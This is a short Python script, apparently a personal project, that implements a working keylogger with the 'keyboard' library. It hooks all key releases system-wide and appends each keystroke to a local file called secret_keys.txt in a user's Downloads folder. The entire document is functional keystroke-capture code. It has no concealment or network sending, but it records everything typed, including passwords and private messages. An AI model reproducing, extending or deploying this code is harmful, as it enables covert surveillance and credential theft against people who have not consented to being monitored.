import keyboard

class Keylogger():
    def __init__(self, log_filename = None , func = None):
        if log_filename:
            self.f = open(log_filename,"w")
            self.func = func
            if not self.func:
                self.func = self.callback
        else:
            self.func = func
        

    def start_log(self):
        keyboard.on_release(callback=self.func)
        keyboard.wait()

    def callback(self, event):
        button = event.name
        if button == "space":
            button = " "
        elif button == "enter":
            button = "\n"
        self.f.write(button)
        self.f.flush()

if __name__ == "__main__":
    Keylogger_obj = Keylogger("C:\\Users\\hyani\\Downloads\\secret_keys.txt")
    Keylogger_obj.start_log()
